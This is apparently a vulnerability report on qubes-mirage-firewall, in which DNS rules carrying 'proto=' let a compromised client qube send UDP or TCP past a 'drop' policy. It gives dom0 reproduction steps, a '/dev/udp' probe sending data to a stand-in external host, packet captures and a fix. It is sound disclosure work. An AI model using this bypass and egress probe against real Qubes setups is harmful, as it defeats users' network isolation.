1. A compromised client qube can bypass the `qvm-firewall` policy set in dom0. With `accept specialtarget=dns proto=udp` followed by `drop`, it can send UDP to any address and port. With `proto=tcp`, it can do the same over TCP. #243 requires both `specialtarget` and `proto` to match before checking the destination. On bare-metal Qubes OS 4.3.2, main (`80bdb884`) forwarded UDP to 198.51.100.7:9999 and 198.51.100.7:53 and TCP SYNs to 198.51.100.7:80 despite `drop`. Only users who add a DNS rule with `proto=` are affected. The defaults have none.

   ```
   # dom0
   qvm-firewall <client> reset
   qvm-firewall <client> del --rule-no 0
   qvm-firewall <client> add accept specialtarget=dns proto=udp
   qvm-firewall <client> add drop
   # net qube
   sudo tcpdump -nn -i <vif of the mirage firewall> udp port 9999
   # client qube
   echo test > /dev/udp/198.51.100.7/9999
   ```

   My Python probe sent UDP to the same address and port.

   Expected: only DNS to the Qubes DNS addresses on port 53 leaves the firewall.
   Actual: the packet to 198.51.100.7:9999 leaves the firewall.

   With `proto=`, the firewall ignores `specialtarget`: https://github.com/mirage/qubes-mirage-firewall/blob/80bdb88499771ed74fbeae001f24b58643a2acbb/rules.ml#L36-L41

   Workaround: use `accept specialtarget=dns` without `proto=`.

   I posted the results in #243: on the same machine, both `proto=udp` and `proto=tcp` allowed only DNS to the Qubes DNS addresses on port 53.

2. Between client qubes behind the same Mirage firewall, only the sender's rules apply. The default `accept` rule forwards it. The Linux sys-firewall behaves differently. The Qubes docs say "Normally any networking traffic between qubes is prohibited for security reasons" (https://doc.qubes-os.org/en/latest/user/security-in-qubes/firewall.html#enabling-networking-between-two-qubes). In #243, palainp wrote that this traffic should probably be denied unless explicitly allowed. That behaviour change needs a separate PR. I didn't test it.

Results and raw log links: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/e6bda3776427a7e9055fb846d404bca05c7996d2/proofs/mirage__qubes-mirage-firewall__243-244/README.md

<details><summary>Decisive lines (net qube capture on the firewall's vif, client probe results)</summary>

main `80bdb884`, rules `accept proto=udp specialtarget=dns`, `drop`:
```
vif411.0 UDP 10.137.0.7:21252 > 198.51.100.7:9999 payload=b'A-ext-9999'
vif411.0 UDP 10.137.0.7:12203 > 198.51.100.7:53 payload=b'A-ext-53'
udp:198.51.100.7:9999:A-ext-9999         -> reply b'echo:A-ext-9999'
```
#243 `9a2b99ed`, same rules:
```
dnsudp:10.139.1.1:example.com            -> reply 198.51.100.7
udp:198.51.100.7:9999:A-ext-9999         -> no reply (TimeoutError)
udp:198.51.100.7:53:A-ext-53             -> no reply (TimeoutError)
```
</details>

Written with AI assistance: AI models found the bug, ran the tests on Qubes OS 4.3.2 and wrote this text, without a manual re-run.
